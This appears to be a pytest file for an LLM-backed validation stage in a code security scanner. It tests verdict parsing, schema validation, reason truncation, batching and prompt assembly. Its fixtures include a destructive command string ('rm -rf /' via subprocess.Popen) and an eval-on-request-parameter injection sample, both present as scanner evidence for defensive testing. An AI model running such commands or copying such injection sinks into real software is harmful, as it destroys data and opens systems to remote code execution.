        """When the LLM omits a finding, we default to UNCERTAIN (never drop)."""
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = "[]"  # LLM returned empty array — omitted everything.
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        assert len(result) == 1
        assert result[0].verdict == "uncertain"
        assert result[0].confidence == 0.3  # default conservative
        assert any("omitted" in w for w in ctx.warnings)

    @pytest.mark.asyncio
    async def test_invalid_verdict_dropped(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "regex.rce", "verdict": "MAYBE", "reason": "bad verdict"},
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        assert result == []  # invalid entry dropped
        assert any("invalid" in w or "verdict" in w for w in ctx.warnings)

    @pytest.mark.asyncio
    async def test_agree_missing_severity_dropped(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "regex.rce", "verdict": "AGREE",
             "confidence": 0.9, "reason": "no severity"},
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        # A malformed AGREE must not erase the underlying finding.
        assert len(result) == 1
        assert result[0].verdict == "uncertain"
        assert ctx.warnings  # warning recorded

    @pytest.mark.asyncio
    async def test_rule_id_mismatch_dropped(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "wrong.id", "verdict": "AGREE", "severity": "critical",
             "confidence": 0.9, "reason": "mismatch"},
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        # The verdict's rule_id doesn't match any finding → both dropped.
        # The finding gets UNCERTAIN default (LLM omitted it).
        assert len(result) == 1
        assert result[0].verdict == "uncertain"

    @pytest.mark.asyncio
    async def test_reason_too_long_is_truncated_not_dropped(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        """An over-long reason used to drop the whole finding.

        It is now clipped to the stage limit — the verdict (and therefore the
        finding) survives.  The clipping is reported as a warning, not as a
        separate finding.
        """
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
             "confidence": 0.9, "reason": "x" * (_MAX_REASON_CHARS + 1)},  # > current limit
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        agree = [f for f in result if f.rule_id == "code_validate.agree"]
        assert len(agree) == 1
        assert len(agree[0].evidence) <= _MAX_REASON_CHARS
        assert not [f for f in result if f.rule_id.startswith("coverage_gap.")]
        assert any("truncated" in w for w in ctx.warnings)

    @pytest.mark.asyncio
    async def test_duplicate_rule_id_pairs_in_order(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        f1 = make_finding(rule_id="regex.rce", evidence="first hit")
        f2 = make_finding(rule_id="regex.rce", evidence="second hit")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={f1.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
             "confidence": 0.9, "reason": "real"},
            {"rule_id": "regex.rce", "verdict": "DISAGREE", "reason": "FP"},
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [f1, f2], "semgrep": []}
        )

        assert [r.verdict for r in result] == ["agree", "disagree"]


# ─── JSON parsing tolerance ─────────────────────────────────────────────────


class TestJsonParsing:
    """``_parse_llm_response`` tolerates markdown fences + prose."""

    @staticmethod
    def test_plain_json() -> None:
        raw = '[{"rule_id": "r1", "verdict": "AGREE"}]'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{"rule_id": "r1", "verdict": "AGREE"}]

    @staticmethod
    def test_markdown_fence_stripped() -> None:
        raw = '```json\n[{"rule_id": "r1"}]\n```'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{"rule_id": "r1"}]

    @staticmethod
    def test_leading_prose_tolerated() -> None:
        raw = 'Here are the verdicts:\n[{"rule_id": "r1"}]\nDone.'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{"rule_id": "r1"}]

    @staticmethod
    def test_nested_objects_tolerated() -> None:
        raw = '[{"rule_id": "r1", "meta": {"k": "v"}}]'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{"rule_id": "r1", "meta": {"k": "v"}}]

    @staticmethod
    def test_empty_returns_none() -> None:
        assert getattr(CodeValidateStage, "_parse_llm_response")("") is None
        assert getattr(CodeValidateStage, "_parse_llm_response")("   ") is None

    @staticmethod
    def test_no_array_returns_none() -> None:
        assert getattr(CodeValidateStage, "_parse_llm_response")("no json here") is None

    @staticmethod
    def test_non_array_returns_none() -> None:
        # A JSON object (not array) → None.
        assert getattr(CodeValidateStage, "_parse_llm_response")('{"k": "v"}') is None

    @staticmethod
    def test_invalid_json_returns_none() -> None:
        raw = '[{invalid json}]'
        assert getattr(CodeValidateStage, "_parse_llm_response")(raw) is None

    @staticmethod
    def test_non_dict_entries_filtered() -> None:
        raw = '["string", 42, {"rule_id": "r1"}]'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{"rule_id": "r1"}]

    @staticmethod
    def test_bracket_inside_string_is_not_a_boundary() -> None:
        # A naive depth counter would stop at the ``]`` inside ``reason``.
        raw = '[{"rule_id": "r1", "reason": "use ] then [", "verdict": "DISAGREE"}]'
        parsed = getattr(CodeValidateStage, "_parse_llm_response")(raw)
        assert parsed == [{
            "rule_id": "r1", "reason": "use ] then [", "verdict": "DISAGREE",
        }]


# ─── _validate_entry unit tests ─────────────────────────────────────────────


class TestValidateEntry:
    """Direct tests on the schema validator."""

    @staticmethod
    def test_agree_valid() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.9, "reason": "real RCE",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed is not None
        assert parsed["verdict"] == "agree"
        assert parsed["severity"] == "critical"
        assert parsed["confidence"] == 0.9

    @staticmethod
    def test_disagree_valid_optional_fields() -> None:
        entry = {"rule_id": "r1", "verdict": "DISAGREE", "reason": "FP"}
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed["verdict"] == "disagree"
        assert parsed["severity"] is None
        assert parsed["confidence"] is None

    @staticmethod
    def test_uncertain_with_confidence_valid() -> None:
        entry = {
            "rule_id": "r1", "verdict": "UNCERTAIN",
            "confidence": 0.5, "reason": "ambiguous",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed["confidence"] == 0.5

    @staticmethod
    def test_rule_id_mismatch() -> None:
        entry = {"rule_id": "wrong", "verdict": "AGREE", "reason": "x"}
        parsed, err = _validate_entry(entry, "r1")
        assert err is not None
        assert "mismatch" in err

    @staticmethod
    def test_agree_missing_severity() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE",
            "confidence": 0.9, "reason": "x",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is not None
        assert "severity" in err

    @staticmethod
    def test_agree_confidence_out_of_range() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "critical",
            "confidence": 1.5, "reason": "x",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is not None

    @staticmethod
    def test_agree_confidence_percent_string_normalized() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "Critical",
            "confidence": "85%", "reason": "x",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed["severity"] == "critical"
        assert parsed["confidence"] == pytest.approx(0.85)

    @staticmethod
    def test_agree_confidence_percent_number_normalized() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "high",
            "confidence": 85, "reason": "x",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed["confidence"] == pytest.approx(0.85)

    @staticmethod
    def test_agree_confidence_negative_rejected() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "high",
            "confidence": -0.1, "reason": "x",
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is not None

    @staticmethod
    def test_non_dict_entry() -> None:
        parsed, err = _validate_entry("not a dict", "r1")
        assert err is not None
        assert parsed is None


# ─── LLM exception isolation ────────────────────────────────────────────────


class TestLLMExceptionIsolation:
    """A failing LLM call drops only that batch; other batches unaffected."""

    @pytest.mark.asyncio
    async def test_llm_exception_one_batch_other_succeeds(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        # Two findings in DISJOINT files → disjoint clusters → two batches.
        f1 = make_finding(rule_id="r1", file_path="a.py", line_number=1, evidence="x" * 80)
        f2 = make_finding(rule_id="r2", file_path="b.py", line_number=1, evidence="y" * 80)
        ctx = _build_ctx(chunks={
            "a.py": [FileChunk("a.py", 1, 10, True, "x" * 1500)],
            "b.py": [FileChunk("b.py", 1, 10, True, "y" * 1500)],
        })

        call_count = 0

        async def _chat(system: str, user: str) -> str:
            nonlocal call_count
            call_count += 1
            if "r1" in user:
                raise RuntimeError("LLM down")
            return json.dumps([{
                "rule_id": "r2", "verdict": "AGREE", "severity": "critical",
                "confidence": 0.9, "reason": "real",
            }])

        llm = MagicMock()
        llm.chat = _chat
        stage = CodeValidateStage()
        setattr(stage, "_llm", llm)

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [f1, f2], "semgrep": []},
            max_chars_per_batch=_sharding_budget(stage, ctx, f1),  # force two batches
        )

        # r1's batch failed → degraded to uncertain; r2's batch succeeded.
        assert len(result) == 2
        by_rule = {f.rule_id: f for f in result}
        assert set(by_rule) == {"code_validate.uncertain", "code_validate.agree"}
        assert by_rule["code_validate.uncertain"].verdict == "uncertain"
        assert by_rule["code_validate.agree"].verdict == "agree"
        assert any("LLM call failed" in w for w in ctx.warnings)


# ─── Prompt substitution ───────────────────────────────────────────────────


class TestPromptSubstitution:
    """SOURCE SLICES + AST summary (with var_flow) substituted into the prompt.

    This stage does NOT use SKILL.md — "declared-vs-actual" judgment is
    llm_tp4's job.  Source slices come from ``_slice_source`` over the
    dedup'd call-chain ranges; AST summary carries dangerous_calls + var_flow.
    """

    @pytest.mark.asyncio
    async def test_source_slices_only_when_single_batch(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        """Single-batch path: SOURCE covers everything → AST section DROPPED
        (SOURCE/AST is EITHER/OR, not both — AST would be redundant).
        """
        finding = make_finding(rule_id="regex.rce", file_path="evil.py", line_number=2)
        ast_summary = {"dangerous_calls": [{"call": "subprocess.Popen", "line": 2}]}
        chunk = make_chunk(
            content="import subprocess\nsubprocess.Popen('ls')\n",
            file_path="evil.py", start_line=1, end_line=2,
            ast_summary=ast_summary,
        )
        ctx = _build_ctx(
            skill_md="# My Skill\nDoes documented RCE.",  # MUST be ignored
            chunks={finding.file_path: [chunk]},
        )

        captured: dict[str, str] = {"user": ""}

        async def _chat(system: str, user: str) -> str:
            captured["user"] = user
            return json.dumps([{
                "rule_id": "regex.rce", "verdict": "DISAGREE", "reason": "documented",
            }])

        llm = MagicMock()
        llm.chat = _chat
        stage = CodeValidateStage()
        setattr(stage, "_llm", llm)

        await stage.run(ctx=ctx, upstream={"regex_code": [finding], "semgrep": []})

        # SKILL.md content NOT in the prompt (this stage ignores docs).
        assert "My Skill" not in captured["user"]
        # Source slice IS present (the call chain around the finding).
        assert "subprocess.Popen" in captured["user"]
        assert "evil.py:" in captured["user"]  # slice header
        # AST section DROPPED on the single-batch path (SOURCE alone suffices).
        # The only clean signal is the sentinel removal — prompt prose mentions
        # "AST SUMMARY" / "var_flow" / field names in its teaching paragraph
        # regardless of whether the section was injected.  Sentinels never
        # appear in the prose, so their absence proves the section was dropped.
        assert "<<<AST_SECTION_BEGIN>>>" not in captured["user"]
        assert "<<<AST_SECTION_END>>>" not in captured["user"]
        assert "<<<AST_SUMMARY>>>" not in captured["user"]
        # And the AST JSON payload (which the prose never quotes verbatim) is
        # absent: dangerous_calls only appears as a JSON key in the AST block.
        assert "dangerous_calls" not in captured["user"]
        # No substitution errors surfaced as warnings.
        assert not any("replace" in w.lower() for w in ctx.warnings)

    @pytest.mark.asyncio
    async def test_ast_injected_when_sharded(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        """Sharded path: SOURCE is per-batch slices → AST injected as the
        cross-batch structural view (the EITHER/OR goes the other way).
        """
        # Two findings in DISJOINT files, tiny budget → two batches → send_ast.
        f1 = make_finding(rule_id="r1", file_path="a.py", line_number=2)
        f2 = make_finding(rule_id="r2", file_path="b.py", line_number=2)
        ast = {"dangerous_calls": [{"call": "subprocess.run", "line": 2}]}
        ctx = _build_ctx(chunks={
            "a.py": [FileChunk("a.py", 1, 10, True,
                "import subprocess\nsubprocess.run('x')\n" + "x" * 1500,
                ast_summary=ast)],
            "b.py": [FileChunk("b.py", 1, 10, True,
                "import os\nos.system('y')\n" + "y" * 1500,
                ast_summary=ast)],
        })

        captured: list[str] = []

        async def _chat(system: str, user: str) -> str:
            captured.append(user)
            rid = "r1" if "r1" in user else "r2"
            return json.dumps([{"rule_id": rid, "verdict": "UNCERTAIN", "reason": "x"}])

        llm = MagicMock()
        llm.chat = _chat
        stage = CodeValidateStage()
        setattr(stage, "_llm", llm)

        await stage.run(
            ctx=ctx, upstream={"regex_code": [f1, f2], "semgrep": []},
            max_chars_per_batch=_sharding_budget(
                stage, ctx, f1, (f2,)
            ),  # force shard -> send_ast=True
        )

        assert len(captured) == 2  # two batches
        for user in captured:
            # AST section present on the sharded path.
            assert "dangerous_calls" in user
            assert "assigned_at_lines" in user
            # Per-batch SOURCE slice also present (placeholder substituted).
            assert "<<<SOURCE>>>" not in user
            assert ".py:" in user  # slice header

    @pytest.mark.asyncio
    async def test_no_source_chunks_still_runs(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        """Source absent → empty slices; stage still runs on AST + evidence."""
        finding = make_finding(rule_id="regex.rce")
        ctx = _build_ctx()  # no chunks configured → empty slices
        ctx.warnings: list[str] = []

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "UNCERTAIN", "reason": "no source",
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        assert len(result) == 1
        assert result[0].verdict == "uncertain"


# ─── Upstream merging ───────────────────────────────────────────────────────


class TestUpstreamMerging:
    """Regex + semgrep findings merged into one validation pass."""

    @pytest.mark.asyncio
    async def test_regex_and_semgrep_findings_both_validated(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        regex_f = make_finding(rule_id="regex.rce", stage="regex_code",
                               evidence="subprocess.Popen('rm -rf /')")
        semgrep_f = make_finding(rule_id="semgrep.eval", stage="semgrep",
                                 evidence="eval(request.GET['cmd'])")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={regex_f.file_path: [chunk]})

        llm_resp = json.dumps([
            {"rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
             "confidence": 0.9, "reason": "real"},
            {"rule_id": "semgrep.eval", "verdict": "DISAGREE", "reason": "FP"},
        ])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx,
            upstream={"regex_code": [regex_f], "semgrep": [semgrep_f]},
        )

        assert len(result) == 2
        refers = {f.refers_to[0] for f in result}
        assert refers == {"regex.rce", "semgrep.eval"}

    @pytest.mark.asyncio
    async def test_missing_upstream_keys_treated_empty(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.9, "reason": "real",
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        # Only regex key present; semgrep key absent.
        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding]}  # no "semgrep" key
        )

        assert len(result) == 1
        assert result[0].verdict == "agree"

    @pytest.mark.asyncio
    async def test_malformed_agree_is_downgraded_not_dropped(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce")
        ctx = _build_ctx(chunks={finding.file_path: [make_chunk()]})
        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "AGREE",
            "severity": "not-a-severity", "confidence": 0.9, "reason": "x",
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(ctx=ctx, upstream={"regex_code": [finding]})

        assert len(result) == 1
        assert result[0].verdict == "uncertain"
        assert result[0].refers_to == ("regex.rce",)
        assert any("invalid LLM entry" in warning for warning in ctx.warnings)


# ─── Reason truncation (evidence clipping, verdict preserved) ───────────────


class TestReasonTruncation:
    """An over-long validator ``reason`` is clipped — never a dropped finding.

    Before this change ``_validate_entry`` rejected any reason longer than
    400 chars, the entry became invalid, and the stage ``continue``d — the
    whole finding (often a confirmed critical AGREE) vanished from the
    report with no trace in the score.
    """

    @staticmethod
    def _long_reason(n: int = _MAX_REASON_CHARS + 200) -> str:
        return "r" * n

    @pytest.mark.asyncio
    async def test_long_reason_keeps_the_verdict_and_the_finding(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce", severity="critical")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.85, "reason": self._long_reason(),
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        verdicts = [f for f in result if f.rule_id == "code_validate.agree"]
        assert len(verdicts) == 1, "the finding must NOT be dropped"
        v = verdicts[0]
        assert v.verdict == "agree"
        assert v.severity == "critical"
        assert v.confidence == 0.85
        assert len(v.evidence) <= _MAX_REASON_CHARS

    @pytest.mark.asyncio
    async def test_long_reason_is_truncated_without_a_coverage_gap(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce", severity="critical")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.85, "reason": self._long_reason(),
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        assert not [f for f in result if f.rule_id.startswith("coverage_gap.")]
        agree = [f for f in result if f.rule_id == "code_validate.agree"]
        assert len(agree) == 1
        assert len(agree[0].evidence or "") <= _MAX_REASON_CHARS
        assert any("truncated" in w for w in ctx.warnings)

    @pytest.mark.asyncio
    async def test_disagree_with_long_reason_is_not_resurrected(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        """A rejected finding stays rejected — the gap does not revive it."""
        finding = make_finding(rule_id="regex.rce", severity="critical")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "DISAGREE",
            "reason": self._long_reason(),
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        # The disagree finding exists (severity "none" → not counted) …
        dis = [f for f in result if f.rule_id == "code_validate.disagree"]
        assert len(dis) == 1
        assert dis[0].severity == "none"
        # … but no coverage-gap finding resurrects it into the score.
        assert not [f for f in result if f.rule_id.startswith("coverage_gap.")]

    @pytest.mark.asyncio
    async def test_short_reason_emits_no_coverage_gap(
        self, make_finding: Any, make_chunk: Any
    ) -> None:
        finding = make_finding(rule_id="regex.rce", severity="critical")
        chunk = make_chunk()
        ctx = _build_ctx(chunks={finding.file_path: [chunk]})

        llm_resp = json.dumps([{
            "rule_id": "regex.rce", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.85, "reason": "short and precise",
        }])
        stage = CodeValidateStage()
        setattr(stage, "_llm", _make_llm_mock(llm_resp))

        result = await stage.run(
            ctx=ctx, upstream={"regex_code": [finding], "semgrep": []}
        )

        assert len(result) == 1
        assert result[0].rule_id == "code_validate.agree"

    @staticmethod
    def test_validate_entry_reports_the_truncation() -> None:
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.9, "reason": "x" * (_MAX_REASON_CHARS + 200),
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed is not None
        assert parsed["reason_truncated"] is True
        assert parsed["reason_original_length"] == _MAX_REASON_CHARS + 200
        assert len(parsed["reason"]) <= _MAX_REASON_CHARS

    @staticmethod
    def test_reason_below_cap_is_kept_whole() -> None:
        reason = "x" * (_MAX_REASON_CHARS - 100)
        entry = {
            "rule_id": "r1", "verdict": "AGREE", "severity": "critical",
            "confidence": 0.9, "reason": reason,
        }
        parsed, err = _validate_entry(entry, "r1")
        assert err is None
        assert parsed is not None
        assert parsed["reason_truncated"] is False
        assert parsed["reason"] == reason
